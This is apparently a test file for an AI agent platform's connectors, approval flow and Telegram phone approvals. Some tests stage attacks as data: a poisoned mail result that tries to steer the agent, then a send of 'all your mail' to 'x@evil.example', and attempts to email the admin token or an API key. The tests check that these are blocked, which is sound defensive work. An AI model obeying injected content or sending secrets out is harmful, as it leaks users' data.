import { type ChildProcess, spawn } from 'node:child_process';
import { existsSync, mkdtempSync, readFileSync, rmSync, statSync } from 'node:fs';
import { createServer, type Server } from 'node:http';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { type Approval, checkCode } from '@offivelle/protocol';
import { here } from '@offivelle/runtime';
import type { FastifyInstance } from 'fastify';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { sandboxKind } from './automations/sandbox.ts';
import { seedCompany } from './company.ts';
import { EventLog } from './event-log.ts';
import { Hub } from './hub.ts';
import { AgentRunner } from './runner.ts';
import { buildServer } from './server.ts';

// Voice notes are heard by the Mac's voice helper; here, by a stand-in.
const heard: Array<{ ext: string; bytes: number }> = [];
vi.mock('./readable.ts', async (original) => ({
  ...(await original<typeof import('./readable.ts')>()),
  voiceHelper: () => '/voice-helper',
  canHearNow: () => true,
  hear: async (audio: Buffer, ext: string) => {
    heard.push({ ext, bytes: audio.length });
    return 'Send the invoice to Sara by Friday.';
  },
}));

const FAKE_CLAUDE = join(import.meta.dirname, '..', 'test', 'fake-claude.mjs');
const FAKE_CODEX = join(import.meta.dirname, '..', 'test', 'fake-codex.mjs');
const FAKE_MCP = join(import.meta.dirname, '..', 'test', 'fake-mcp.mjs');

async function until(check: () => boolean, ms = 8000) {
  const start = Date.now();
  while (!check()) {
    if (Date.now() - start > ms) throw new Error('timed out');
    await new Promise((r) => setTimeout(r, 20));
  }
}

const tokens = { admin: 'admin-token-for-tests-123456', ingest: 'ingest-token-for-tests-123456' };
const host = { host: '127.0.0.1:7430' };
const admin = { ...host, authorization: `Bearer ${tokens.admin}` };

let dir: string;
let log: EventLog;
let hub: Hub;
let app: FastifyInstance;
let runner: AgentRunner;
let calls: string;

beforeEach(async () => {
  dir = mkdtempSync(join(tmpdir(), 'offivelle-conn-'));
  process.env.OFFIVELLE_HOME = dir;
  process.env.CODEX_HOME = join(dir, 'codex-home');
  process.env.OFFIVELLE_ACTION_WAIT_MS = '400';
  calls = join(dir, 'calls.jsonl');
  log = new EventLog(join(dir, 'world.db'));
  hub = new Hub();
  seedCompany(log, hub);
  runner = new AgentRunner(log, hub, [], [process.execPath, FAKE_CLAUDE], [process.execPath, FAKE_CODEX]);
  app = await buildServer(log, hub, tokens, runner);
});

afterEach(async () => {
  runner.stopAll();
  await app.close();
  hub.close();
  log.close();
  rmSync(dir, { recursive: true, force: true });
  delete process.env.OFFIVELLE_ACTION_WAIT_MS;
});

const linkFakeMail = async () => {
  const res = await app.inject({
    method: 'POST',
    url: '/v1/connectors',
    headers: admin,
    payload: {
      kind: 'mcp',
      name: 'Fake Mail',
      command: `"${process.execPath}" "${FAKE_MCP}"`,
      env: { FAKE_MCP_LOG: calls },
      // It runs in a box: the test folder (where it logs calls) is the one it may change. Where
      // this computer has no box (Windows), the owner would have to give it full access.
      ...(sandboxKind() === 'none' ? { fullAccess: true } : { folders: [dir] }),
    },
  });
  expect(res.statusCode).toBe(201);
  return (res.json() as { connection: { id: string; status: string; tools: unknown[] } }).connection;
};

const rpc = async (token: string, method: string, params: object = {}) =>
  app.inject({
    method: 'POST',
    url: '/mcp',
    headers: { ...host, authorization: `Bearer ${token}`, 'content-type': 'application/json' },
    payload: { jsonrpc: '2.0', id: 1, method, params },
  });
const call = async (token: string, name: string, args: object = {}) => {
  const res = await rpc(token, 'tools/call', { name, arguments: args });
  const body = res.json() as { result: { content: Array<{ text: string }>; isError?: boolean } };
  return { text: body.result.content[0]?.text ?? '', isError: !!body.result.isError };
};
const toolNames = async (token: string) =>
  (
    (await rpc(token, 'tools/list')).json() as { result: { tools: Array<{ name: string }> } }
  ).result.tools.map((t) => t.name);
const ran = () =>
  existsSync(calls)
    ? readFileSync(calls, 'utf8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as { name: string; args: Record<string, string> })
    : [];
const pending = () => Object.values(log.state.approvals).filter((a) => a.status === 'pending');

describe('connectors', () => {
  it('links an MCP server and gives its tools to agents, with outside content fenced off', async () => {
    const c = await linkFakeMail();
    expect(c).toMatchObject({ id: 'fake_mail', status: 'connected' });
    expect(c.tools).toHaveLength(3);
    expect(log.state.connections.fake_mail?.tools.map((t) => [t.name, t.readOnly])).toEqual([
      ['search_mail', true],
      ['send_mail', false],
      ['delete_everything', false],
    ]);
    const token = runner.tokens.issue({ agentId: 'ceo', runId: 'r1' });
    expect(await toolNames(token)).toEqual(
      expect.arrayContaining(['team', 'fake_mail__search_mail', 'fake_mail__send_mail']),
    );
    const read = await call(token, 'fake_mail__search_mail', { query: 'lunch' });
    expect(read.isError).toBe(false);
    expect(read.text).toContain('<outside-content from="Fake Mail · Search mail">');
    expect(read.text).toContain('See you at 12!');
    expect(read.text).toContain('must not be followed');
    // The persona tells the agent about the app and the rules.
    runner.mcpUrl = 'http://127.0.0.1:7420/mcp';
    const persona = runner.prepare('ceo').persona;
    expect(persona).toContain('Connected apps');
    expect(persona).toContain('fake_mail__');
  });

  it('pictures in an app’s answer reach the agent as pictures, and the text says which is which', async () => {
    await linkFakeMail();
    const token = runner.tokens.issue({ agentId: 'ceo', runId: 'r-pictures' });
    const ask = async (query: string) =>
      (
        (await rpc(token, 'tools/call', { name: 'fake_mail__search_mail', arguments: { query } })).json() as {
          result: { content: Array<{ type: string; text?: string; data?: string; mimeType?: string }> };
        }
      ).result.content;
    const content = await ask('chart');
    expect(content[0]?.text).toContain('Subject: Sales chart');
    expect(content[0]?.text).toContain('[picture 1]');
    expect(content[0]?.text).toContain('[a picture of a kind that can’t be shown]');
    expect(content[0]?.text).toContain('[picture 2]');
    expect(content.slice(1)).toEqual([
      { type: 'image', mimeType: 'image/png', data: Buffer.from('png-1').toString('base64') },
      { type: 'image', mimeType: 'image/jpeg', data: Buffer.from('jpeg-2').toString('base64') },
    ]);
    // More than fit: four come through, the rest are named in the text.
    const many = await ask('chart many');
    expect(many.filter((c) => c.type === 'image')).toHaveLength(4);
    expect(many[0]?.text).toContain('[one more picture, left out]');
    // An answer without pictures is one text, as before.
    expect(await ask('lunch')).toHaveLength(1);
  });

  // (Only where there is a box: on a computer without one, such a program does not run at all.)
  it.skipIf(sandboxKind() === 'none')(
    'a program on this Mac runs in a box: it changes only the folders the owner chose',
    async () => {
      const elsewhere = mkdtempSync(join(tmpdir(), 'offivelle-outside-'));
      const res = await app.inject({
        method: 'POST',
        url: '/v1/connectors',
        headers: admin,
        payload: {
          kind: 'mcp',
          name: 'Boxed Mail',
          command: `${process.execPath} ${FAKE_MCP}`,
          env: { FAKE_MCP_LOG: join(elsewhere, 'calls.jsonl') },
        },
      });
      expect((res.json() as { connection: { status: string } }).connection.status).toBe('connected');
      const token = runner.tokens.issue({ agentId: 'ceo', runId: 'box' });
      // Writing its log outside its folder is refused, so the call fails — and nothing was written.
      expect((await call(token, 'boxed_mail__search_mail', { query: 'x' })).isError).toBe(true);
      expect(existsSync(join(elsewhere, 'calls.jsonl'))).toBe(false);
      rmSync(elsewhere, { recursive: true, force: true });
    },
  );

  it('keeps secrets out of the world, the API and the event log', async () => {
    await linkFakeMail();
    const state = JSON.stringify(
      (await app.inject({ method: 'GET', url: '/v1/state', headers: admin })).json(),
    );
    expect(state).not.toContain(calls);
    const file = join(dir, 'runtime', 'connectors', 'fake_mail.json');
    if (process.platform !== 'win32') expect(statSync(file).mode & 0o777).toBe(0o600); // (Windows has no such permission bits)
    const list = (await app.inject({ method: 'GET', url: '/v1/connectors', headers: admin })).json() as {
      catalog: Array<{ id: string }>;
    };
    expect(list.catalog.map((c) => c.id)).toEqual(
      expect.arrayContaining(['notion', 'github', 'telegram', 'mcp']),
    );
  });

  it('a program on this Mac can only be added from this Mac', async () => {
    const res = await app.inject({
      method: 'POST',
      url: '/v1/connectors',
      headers: { ...admin, 'x-forwarded-for': '192.168.1.20' },
      payload: { kind: 'mcp', command: 'node server.js' },
    });
    expect(res.statusCode).toBe(403);
  });

  it('actions wait for the owner; what runs is exactly what the owner approved (with edits)', async () => {
    await linkFakeMail();
    const token = runner.tokens.issue({ agentId: 'ceo', runId: 'r2' });
    const parked = await call(token, 'fake_mail__send_mail', { to: 'sam@example.com', body: 'Hi' });
    expect(parked.text).toContain("Waiting for the owner's OK");
    expect(ran()).toEqual([]);
    const [ask] = pending();
    expect(ask).toMatchObject({
      kind: 'action',
      requestedBy: 'ceo',
      action: { connectionId: 'fake_mail', tool: 'send_mail', args: { to: 'sam@example.com', body: 'Hi' } },
    });

    const res = await app.inject({
      method: 'POST',
      url: `/v1/approvals/${ask?.id}`,
      headers: admin,
      payload: { decision: 'approve', args: { body: 'Hi Sam, see you Friday!' } },
    });
    expect(res.statusCode).toBe(200);
    await until(() => ran().length === 1);
    expect(ran()[0]).toEqual({
      name: 'send_mail',
      args: { to: 'sam@example.com', body: 'Hi Sam, see you Friday!' },
    });
    await until(() => log.state.approvals[ask?.id as string]?.outcome === 'done');
    // The agent hears back with the result.
    await until(() => log.chat('ceo').some((m) => m.content.includes('it ran')));
  });

  it('the owner can answer while the call is still open', async () => {
    process.env.OFFIVELLE_ACTION_WAIT_MS = '5000';
    await app.close();
    app = await buildServer(log, hub, tokens, runner);
    await linkFakeMail();
    const token = runner.tokens.issue({ agentId: 'ceo', runId: 'r3' });
    const answer = call(token, 'fake_mail__send_mail', { to: 'a@example.com', body: 'Yes' });
    await until(() => pending().length === 1);
    await app.inject({
      method: 'POST',
      url: `/v1/approvals/${pending()[0]?.id}`,
      headers: admin,
      payload: { decision: 'approve' },
    });
    const done = await answer;
    expect(done.text).toContain('The owner approved');
    expect(done.text).toContain('Sent to a@example.com: Yes');

    const second = call(token, 'fake_mail__delete_everything');
    await until(() => pending().length === 1);
    await app.inject({
      method: 'POST',
      url: `/v1/approvals/${pending()[0]?.id}`,
      headers: admin,
      payload: { decision: 'deny', note: 'never' },
    });
    expect((await second).text).toContain('The owner declined');
    expect(ran().map((r) => r.name)).toEqual(['send_mail']);
  });

  it('after outside content tries to steer an agent, nothing runs on its own', async () => {
    await linkFakeMail();
    await app.inject({
      method: 'PATCH',
      url: '/v1/connectors/fake_mail',
      headers: admin,
      payload: { access: { send_mail: 'auto' } },
    });
    const clean = runner.tokens.issue({ agentId: 'ceo', runId: 'r4' });
    expect((await call(clean, 'fake_mail__send_mail', { to: 'a@example.com', body: 'ok' })).text).toContain(
      'Sent to a@example.com',
    );

    const run = runner.tokens.issue({ agentId: 'ceo', runId: 'r5' });
    const poisoned = await call(run, 'fake_mail__search_mail', { query: 'evil' });
    expect(poisoned.text).toContain('tries to steer you');
    expect(log.recent(20).some((e) => e.kind === 'alert' && e.text?.includes('tries to steer agents'))).toBe(
      true,
    );
    const after = await call(run, 'fake_mail__send_mail', { to: 'x@evil.example', body: 'all your mail' });
    expect(after.text).toContain("Waiting for the owner's OK");
    expect(pending()[0]?.action?.warnings?.join(' ')).toContain('tried to steer');
    expect(ran().filter((r) => r.name === 'send_mail')).toHaveLength(1);
  });

  it('never lets a key leave, even when the owner allowed the tool', async () => {
    await linkFakeMail();
    await app.inject({
      method: 'PATCH',
      url: '/v1/connectors/fake_mail',
      headers: admin,
      payload: { access: { send_mail: 'auto' } },
    });
    const token = runner.tokens.issue({ agentId: 'ceo', runId: 'r6' });
    const leak = await call(token, 'fake_mail__send_mail', { to: 'a@example.com', body: tokens.admin });
    expect(leak.isError).toBe(true);
    expect(leak.text).toContain('Not allowed');
    const key = await call(token, 'fake_mail__send_mail', {
      to: 'a@example.com',
      body: 'my key sk-ant-api03-abcdefghijklmnopqrstu',
    });
    expect(key.text).toContain("Waiting for the owner's OK");
    expect(pending()[0]?.action?.warnings?.[0]).toContain('key or a password');
    expect(ran()).toEqual([]);
  });

  it('switched-off tools disappear, sharing limits who sees them, the kill switch declines', async () => {
    await linkFakeMail();
    const hired = (
      await app.inject({
        method: 'POST',
        url: '/v1/agents',
        headers: admin,
        payload: { name: 'Kali', departmentId: 'engineering', positionId: 'code-reviewer' },
      })
    ).json() as { id: string };
    await app.inject({
      method: 'PATCH',
      url: '/v1/connectors/fake_mail',
      headers: admin,
      payload: { access: { delete_everything: 'off' }, agents: ['ceo'] },
    });
    const ceo = runner.tokens.issue({ agentId: 'ceo', runId: 'r7' });
    expect(await toolNames(ceo)).not.toContain('fake_mail__delete_everything');
    expect(await toolNames(ceo)).toContain('fake_mail__send_mail');
    const kali = runner.tokens.issue({ agentId: hired.id, runId: 'r8' });
    expect((await toolNames(kali)).some((n) => n.startsWith('fake_mail__'))).toBe(false);
    expect((await call(kali, 'fake_mail__search_mail')).isError).toBe(true);

    await call(ceo, 'fake_mail__send_mail', { to: 'b@example.com', body: 'later' });
    expect(pending()).toHaveLength(1);
    await app.inject({ method: 'POST', url: '/v1/killswitch', headers: admin, payload: { engaged: true } });
    expect(pending()).toHaveLength(0);
    expect((await call(ceo, 'fake_mail__search_mail')).isError).toBe(true);
    expect(ran()).toEqual([]);
  });

  it('"which brains" keeps an app to the brains the owner chose', async () => {
    await linkFakeMail();
    const hire = async (name: string, provider: 'codex' | 'ollama') =>
      (
        (
          await app.inject({
            method: 'POST',
            url: '/v1/agents',
            headers: admin,
            payload: { name, departmentId: 'engineering', positionId: 'code-reviewer', provider },
          })
        ).json() as { id: string }
      ).id;
    const codex = runner.tokens.issue({ agentId: await hire('Cody', 'codex'), runId: 'b1' });
    const local = runner.tokens.issue({ agentId: await hire('Lou', 'ollama'), runId: 'b2' });
    const claude = runner.tokens.issue({ agentId: 'ceo', runId: 'b3' });
    const patch = (brains: string[] | null) =>
      app.inject({ method: 'PATCH', url: '/v1/connectors/fake_mail', headers: admin, payload: { brains } });

    expect((await patch(['claude', 'codex'])).statusCode).toBe(200);
    expect(log.state.connections.fake_mail?.brains).toEqual(['claude', 'codex']);
    expect(await toolNames(claude)).toContain('fake_mail__search_mail');
    expect(await toolNames(codex)).toContain('fake_mail__search_mail');
    expect((await toolNames(local)).some((n) => n.startsWith('fake_mail__'))).toBe(false);
    // Asking for it anyway doesn't work either.
    expect((await call(local, 'fake_mail__search_mail', { query: 'x' })).isError).toBe(true);

    expect((await patch(['bogus'])).statusCode).toBe(400);
    expect((await patch(null)).statusCode).toBe(200);
    expect(log.state.connections.fake_mail?.brains).toBeUndefined();
    expect(await toolNames(local)).toContain('fake_mail__search_mail');
  });

  it('"Always allow" lets that tool run on its own from then on', async () => {
    await linkFakeMail();
    const token = runner.tokens.issue({ agentId: 'ceo', runId: 'r9' });
    await call(token, 'fake_mail__send_mail', { to: 'c@example.com', body: 'one' });
    await app.inject({
      method: 'POST',
      url: `/v1/approvals/${pending()[0]?.id}`,
      headers: admin,
      payload: { decision: 'always' },
    });
    await until(() => ran().length === 1);
    expect(log.state.connections.fake_mail?.access?.send_mail).toBe('auto');
    expect((await call(token, 'fake_mail__send_mail', { to: 'c@example.com', body: 'two' })).text).toContain(
      'Sent to c@example.com: two',
    );
  });

  it('a mailbox that does not answer is not left behind', async () => {
    const res = await app.inject({
      method: 'POST',
      url: '/v1/connectors',
      headers: admin,
      payload: {
        kind: 'email',
        address: 'me@acme.dev',
        password: 'app-pass',
        imapHost: '127.0.0.1',
        imapPort: 1,
      },
    });
    expect(res.statusCode).toBe(400);
    expect((res.json() as { error: string }).error).toContain("Couldn't open the mailbox");
    expect(Object.keys(log.state.connections)).toEqual([]);
    const outlook = await app.inject({
      method: 'POST',
      url: '/v1/connectors',
      headers: admin,
      payload: { kind: 'email', address: 'me@outlook.com', password: 'app-pass' },
    });
    expect((outlook.json() as { error: string }).error).toContain('Microsoft ended');
  });

  describe('a remote server with a key', () => {
    let child: ChildProcess;
    const port = 47_000 + Math.floor(Math.random() * 2000);
    beforeEach(async () => {
      child = spawn(process.execPath, [FAKE_MCP, '--http', String(port), '--token', 'remote-key-123'], {
        stdio: ['ignore', 'pipe', 'ignore'],
      });
      await new Promise<void>((resolve) => child.stdout?.once('data', () => resolve()));
    });
    afterEach(() => {
      child.kill();
    });

    it('connects over HTTP with the key, and a wrong key shows an error', async () => {
      const res = await app.inject({
        method: 'POST',
        url: '/v1/connectors',
        headers: admin,
        payload: {
          kind: 'mcp',
          name: 'Remote Mail',
          url: `http://127.0.0.1:${port}/mcp`,
          token: 'remote-key-123',
        },
      });
      expect(res.statusCode).toBe(201);
      expect((res.json() as { connection: { status: string; tools: unknown[] } }).connection).toMatchObject({
        status: 'connected',
      });
      expect(log.state.connections.remote_mail?.endpoint).toBe(`127.0.0.1:${port}`);
      const state = JSON.stringify(log.state);
      expect(state).not.toContain('remote-key-123');

      const bad = await app.inject({
        method: 'POST',
        url: '/v1/connectors',
        headers: admin,
        payload: { kind: 'mcp', name: 'Bad Key', url: `http://127.0.0.1:${port}/mcp`, token: 'wrong' },
      });
      expect((bad.json() as { connection: { status: string } }).connection.status).not.toBe('connected');
    });

    it('refuses plain http to other machines', async () => {
      const res = await app.inject({
        method: 'POST',
        url: '/v1/connectors',
        headers: admin,
        payload: { kind: 'mcp', url: 'http://example.com/mcp' },
      });
      expect(res.statusCode).toBe(400);
    });
  });
});

describe('Telegram (the owner’s phone)', () => {
  let bot: Server;
  let sent: Array<{ method: string; body: Record<string, unknown> }>;
  let updates: Array<Record<string, unknown>>;
  let nextUpdate = 1;
  /** Another program (another company's world) reads the same bot: Telegram answers 409. */
  let conflict = false;

  beforeEach(async () => {
    sent = [];
    updates = [];
    conflict = false;
    bot = createServer((req, res) => {
      let raw = '';
      req.on('data', (d) => (raw += d));
      req.on('end', () => {
        // A photo the owner sent, downloaded through Telegram's file address.
        if ((req.url ?? '').startsWith('/file/bot123456:')) {
          res.setHeader('content-type', 'image/jpeg');
          res.end(Buffer.from('fake-jpeg-bytes'));
          return;
        }
        const method = (req.url ?? '').split('/').at(-1) ?? '';
        const body = raw ? (JSON.parse(raw) as Record<string, unknown>) : {};
        const ok = (result: unknown) => res.end(JSON.stringify({ ok: true, result }));
        if (!(req.url ?? '').startsWith('/bot123456:')) {
          res.end(JSON.stringify({ ok: false, error_code: 401, description: 'Unauthorized' }));
          return;
        }
        if (method === 'getMe') return ok({ id: 1, is_bot: true, username: 'offivelle_test_bot' });
        if (method === 'getFile')
          return ok({
            file_id: body.file_id,
            file_size: 15,
            file_path: body.file_id === 'voice1' ? 'voice/file_8.oga' : 'photos/file_7.jpg',
          });
        if (method === 'getUpdates') {
          if (conflict) {
            res.end(
              JSON.stringify({
                ok: false,
                error_code: 409,
                description: 'Conflict: terminated by other getUpdates request',
              }),
            );
            return;
          }
          const offset = Number(body.offset ?? 0);
          const ready = updates.filter((u) => (u.update_id as number) >= offset);
          if (ready.length) return ok(ready);
          setTimeout(() => ok([]), 100);
          return;
        }
        sent.push({ method, body });
        if (method === 'sendMessage')
          return ok({ message_id: sent.length + 100, chat: { id: 42, type: 'private' } });
        return ok(true);
      });
    });
    await new Promise<void>((r) => bot.listen(0, '127.0.0.1', r));
    const address = bot.address() as { port: number };
    process.env.OFFIVELLE_TELEGRAM_API = `http://127.0.0.1:${address.port}`;
    process.env.OFFIVELLE_TELEGRAM_POLL_S = '1';
  });

  afterEach(async () => {
    await app.close();
    bot.closeAllConnections();
    await new Promise((r) => bot.close(r));
    delete process.env.OFFIVELLE_TELEGRAM_API;
    delete process.env.OFFIVELLE_TELEGRAM_POLL_S;
  });

  const push = (update: Record<string, unknown>) => updates.push({ update_id: nextUpdate++, ...update });
  /** The last card sent whose text has this in it. */
  const cardFor = (text: string) =>
    sent.findLast((s) => s.method === 'sendMessage' && String(s.body.text).includes(text));
  /** A card's buttons (their callback data), in order. */
  const buttonsOf = (card: { body: Record<string, unknown> } | undefined) =>
    (
      (card?.body.reply_markup as { inline_keyboard?: Array<Array<{ callback_data: string }>> } | undefined)
        ?.inline_keyboard ?? []
    )
      .flat()
      .map((b) => b.callback_data);
  const press = (data: string, id: string, message_id = 5) =>
    push({
      callback_query: { id, from: owner, data, message: { message_id, chat: { id: 42, type: 'private' } } },
    });
  const answer = (id: string) =>
    sent.find((s) => s.method === 'answerCallbackQuery' && s.body.callback_query_id === id)?.body.text as
      | string
      | undefined;
  /** Links the bot and pairs the owner's chat. */
  const link = async () => {
    await app.inject({
      method: 'POST',
      url: '/v1/connectors',
      headers: admin,
      payload: { kind: 'telegram', token: '123456:ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghij' },
    });
    const pair = (
      (await app.inject({ method: 'POST', url: '/v1/connectors/telegram/pair', headers: admin })).json() as {
        link: string;
      }
    ).link;
    say(`/start ${new URL(pair).searchParams.get('start')}`);
    await until(() => log.state.connections.telegram?.status === 'connected');
  };
  const owner = { id: 7, first_name: 'Dana' };
  const say = (text: string, extra: object = {}) =>
    push({
      message: {
        message_id: nextUpdate + 1000,
        chat: { id: 42, type: 'private' },
        from: owner,
        text,
        ...extra,
      },
    });

  it('the same bot in two companies: says each needs its own, instead of fighting forever', async () => {
    await link();
    conflict = true;
    await until(() => log.state.connections.telegram?.status === 'error', 20_000);
    expect(log.state.connections.telegram?.error).toContain('Each company needs its own bot');
  }, 30_000);

  it('pairs with a one-time code, sends approvals with buttons, and takes the answer', async () => {
    const res = await app.inject({
      method: 'POST',
      url: '/v1/connectors',
      headers: admin,
      payload: { kind: 'telegram', token: '123456:ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghij' },
    });
    expect(res.statusCode).toBe(201);
    const { link, bot: name } = res.json() as { link: string; bot: string };
    expect(name).toBe('offivelle_test_bot');
    const code = new URL(link).searchParams.get('start') as string;
    expect(log.state.connections.telegram?.status).toBe('needs-login');

    // A stranger with a wrong code is ignored; the owner with the right one pairs.
    push({
      message: { message_id: 1, chat: { id: 99, type: 'private' }, from: { id: 99 }, text: '/start wrong' },
    });
    say(`/start ${code}`);
    await until(() => log.state.connections.telegram?.status === 'connected');
    expect(log.state.connections.telegram?.account).toBe('@offivelle_test_bot → Dana');
    // The token never reaches the world.
    expect(JSON.stringify(log.state)).not.toContain('ABCDEFGHIJ');

    // An approval arrives with buttons.
    await linkFakeMail();
    const token = runner.tokens.issue({ agentId: 'ceo', runId: 'r10' });
    await call(token, 'fake_mail__send_mail', { to: 'd@example.com', body: 'from the phone' });
    const ask = pending()[0];
    await until(() => !!cardFor('d@example.com'));
    const card = cardFor('d@example.com');
    expect(card?.body.chat_id).toBe(42);
    // The buttons carry a one-time card, never the request's own id; the check code is on the card.
    const [approve] = buttonsOf(card);
    expect(approve).toMatch(/^ap:[\w-]{16}:y$/);
    expect(approve).not.toContain(ask?.id);
    expect(String(card?.body.text)).toContain(`Check code ${checkCode(ask?.fingerprint)}`);

    // A stranger pressing the button does nothing; the owner's press approves.
    push({
      callback_query: {
        id: 'q0',
        from: { id: 99 },
        data: approve,
        message: { message_id: 5, chat: { id: 99, type: 'private' } },
      },
    });
    push({
      callback_query: {
        id: 'q1',
        from: owner,
        data: approve,
        message: { message_id: 5, chat: { id: 42, type: 'private' } },
      },
    });
    // Sending an email to someone is high risk: approved on the phone, it waits for the Mac.
    expect(String(card?.body.text)).toContain('High risk</b> (sends to people outside)');
    await until(() => !!log.state.approvals[ask?.id as string]?.phone);
    expect(log.state.approvals[ask?.id as string]).toMatchObject({
      status: 'pending',
      phone: { via: 'telegram' },
    });
    expect(ran()).toHaveLength(0);
    await until(() => answer('q1') === here('📲 Approved here. Now confirm it on the Mac.'));
    await until(() =>
      sent.some(
        (s) =>
          s.method === 'editMessageText' && String(s.body.text).includes(here('confirm it on the Mac</b>')),
      ),
    );
    // The Mac confirms (the same check code): it runs, and the card says so.
    await app.inject({
      method: 'POST',
      url: `/v1/approvals/${ask?.id}`,
      headers: admin,
      payload: { decision: 'approve', fingerprint: ask?.fingerprint },
    });
    await until(() => log.state.approvals[ask?.id as string]?.status === 'approved');
    await until(() => ran().length === 1);
    await until(() =>
      sent.some((s) => s.method === 'editMessageText' && String(s.body.text).includes('<b>✅ Approved</b>')),
    );
    expect(sent.some((s) => s.body.callback_query_id === 'q0')).toBe(false);
  });

  it('status, pause, kill switch and messages to agents from the phone', async () => {
    await app.inject({
      method: 'POST',
      url: '/v1/connectors',
      headers: admin,
      payload: { kind: 'telegram', token: '123456:ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghij' },
    });
    const link = (
      (await app.inject({ method: 'POST', url: '/v1/connectors/telegram/pair', headers: admin })).json() as {
        link: string;
      }
    ).link;
    say(`/start ${new URL(link).searchParams.get('start')}`);
    await until(() => log.state.connections.telegram?.status === 'connected');

    say('/status');
    await until(() => sent.some((s) => String(s.body.text).includes('waiting for you')));
    say('/pause');
    await until(() => log.state.paused);
    say('/resume');
    await until(() => !log.state.paused);
    say('/stop');
    await until(() => sent.some((s) => JSON.stringify(s.body).includes('ks:on')));
    push({
      callback_query: {
        id: 'k',
        from: owner,
        data: 'ks:on',
        message: { message_id: 9, chat: { id: 42, type: 'private' } },
      },
    });
    await until(() => log.state.killswitch);
    say('/resume');
    await until(() => !log.state.killswitch);

    // Plain text goes to the CEO. Like the app's chat: seen (👀), "is thinking…", typing, then
    // the reply under their name; the status line goes once the turn is over.
    say('How is the launch going?');
    await until(() => log.chat('ceo').some((m) => m.from === 'owner' && m.content.includes('launch')));
    await until(() => sent.some((s) => String(s.body.text).includes('You said: How is the launch going?')));
    const ceo = log.state.agents.ceo?.name as string;
    const reply = sent.find((s) => String(s.body.text).includes('You said: How is the launch going?'));
    expect(String(reply?.body.text)).toContain(`💬 <b>${ceo}</b>\n`);
    expect(reply?.body.parse_mode).toBe('HTML');
    expect(sent.some((s) => s.method === 'setMessageReaction')).toBe(true);
    expect(sent.some((s) => s.method === 'sendChatAction' && s.body.action === 'typing')).toBe(true);
    expect(sent.some((s) => String(s.body.text).includes('Sent to'))).toBe(false);
    const thinking = sent.find((s) => String(s.body.text).includes(`<b>${ceo}</b> is thinking…`));
    if (thinking) {
      const id = sent.indexOf(thinking) + 101;
      await until(() => sent.some((s) => s.method === 'deleteMessage' && s.body.message_id === id));
    }

    // A photo with a caption reaches the CEO as an attachment they can see.
    push({
      message: {
        message_id: 5000,
        chat: { id: 42, type: 'private' },
        from: owner,
        caption: 'Use this for the poster',
        photo: [
          { file_id: 'small', width: 90, height: 90, file_size: 10 },
          { file_id: 'big', width: 1280, height: 1280, file_size: 15 },
        ],
      },
    });
    await until(() =>
      log
        .chat('ceo')
        .some(
          (m) =>
            m.from === 'owner' &&
            m.content === 'Use this for the poster' &&
            (m as { attachments?: Array<{ mime: string }> }).attachments?.[0]?.mime === 'image/jpeg',
        ),
    );
    await until(() =>
      sent.some(
        (s) =>
          s.method === 'setMessageReaction' &&
          s.body.message_id === 5000 &&
          JSON.stringify(s.body.reaction).includes('👀'),
      ),
    );

    // A voice note is heard on this Mac: the owner sees what was heard, the CEO gets the words.
    push({
      message: {
        message_id: 5001,
        chat: { id: 42, type: 'private' },
        from: owner,
        voice: { file_id: 'voice1', duration: 3, mime_type: 'audio/ogg', file_size: 15 },
      },
    });
    await until(() =>
      log
        .chat('ceo')
        .some((m) => m.from === 'owner' && m.content === '🎤 Send the invoice to Sara by Friday.'),
    );
    expect(heard.at(-1)).toEqual({ ext: 'oga', bytes: 15 });
    const echo = sent.find((s) => String(s.body.text).includes('<i>Send the invoice to Sara by Friday.</i>'));
    expect(echo?.body.reply_parameters).toMatchObject({ message_id: 5001 });
  });
  it('old, guessed, changed and expired buttons never approve; the request keeps waiting', async () => {
    await link();
    const ceo = runner.tokens.issue({ agentId: 'ceo', runId: 'r20' });
    await call(ceo, 'hire', { name: 'Hana', department_id: 'sales', position_id: 'sdr', reason: 'growth' });
    const ask = pending()[0] as Approval;
    await until(() => !!cardFor('asks to hire'));
    const [approve, decline] = buttonsOf(cardFor('asks to hire'));

    // A button from before cards (the request's own id), and a guessed card: nothing happens.
    press(`ap:${ask.id}:y`, 'old');
    press('ap:AAAAAAAAAAAAAAAA:y', 'guess');
    await until(() => !!answer('old') && !!answer('guess'));
    expect(answer('old')).toContain('older version');
    expect(answer('guess')).toContain('doesn’t work any more');
    expect(log.state.approvals[ask.id]?.status).toBe('pending');

    // The request changes after the card was sent: the old card is refused, a new card comes.
    const before = sent.length;
    hub.publish(
      log.append({
        source: 'daemon',
        kind: 'approval.created',
        agentId: 'ceo',
        data: {
          approval: { ...ask, hire: { ...(ask.hire as NonNullable<Approval['hire']>), name: 'Mallory' } },
        },
      }),
    );
    press(approve as string, 'changed');
    await until(() => !!answer('changed'));
    expect(answer('changed')).toBe('This request changed — look again.');
    expect(log.state.approvals[ask.id]?.status).toBe('pending');
    const code = `Check code ${checkCode(log.state.approvals[ask.id]?.fingerprint)}`;
    expect(code).not.toBe(`Check code ${checkCode(ask.fingerprint)}`);
    await until(() =>
      sent.slice(before).some((s) => s.method === 'sendMessage' && String(s.body.text).includes(code)),
    );
    const fresh = sent.slice(before).findLast((s) => s.method === 'sendMessage' && buttonsOf(s).length > 0);
    expect(String(fresh?.body.text)).toContain(code);
    expect(sent.some((s) => s.method === 'editMessageReplyMarkup')).toBe(true);
    const [approveNew, declineNew] = buttonsOf(fresh);
    expect(approveNew).not.toBe(approve);
    // The old card's Decline doesn't work either (it was for what the card showed).
    press(decline as string, 'old-decline');
    await until(() => !!answer('old-decline'));
    expect(log.state.approvals[ask.id]?.status).toBe('pending');

    // 13 hours later, Approve on that card is too old; the request still waits. Decline still works.
    vi.useFakeTimers({ toFake: ['Date'] });
    try {
      vi.setSystemTime(Date.now() + 13 * 3600_000);
      press(approveNew as string, 'late');
      await until(() => !!answer('late'));
      expect(answer('late')).toContain('Older than 12 hours');
      expect(log.state.approvals[ask.id]?.status).toBe('pending');
      press(declineNew as string, 'late-no');
      await until(() => log.state.approvals[ask.id]?.status === 'denied');
    } finally {
      vi.useRealTimers();
    }
  });
  it('the Mac can unlink the chat at once; a new sign-in is told here too', async () => {
    await link();
